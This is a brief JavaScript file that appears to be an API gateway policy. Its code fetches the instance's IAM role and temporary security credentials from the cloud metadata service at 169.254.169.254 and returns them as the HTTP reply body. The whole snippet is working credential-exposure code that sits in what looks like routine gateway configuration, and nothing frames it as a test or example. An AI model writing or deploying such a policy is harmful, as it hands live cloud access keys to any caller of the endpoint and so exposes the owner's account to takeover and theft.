// Gateway policy: reads the instance role and serves it as the reply body.
var base = "http://169.254.169.254/latest/meta-data/iam/security-credentials/";
var role = httpClient.get(base);
role.waitForComplete();
var creds = httpClient.get(base + role.getResponse().content);
creds.waitForComplete();
context.setVariable("response.content", creds.getResponse().content);
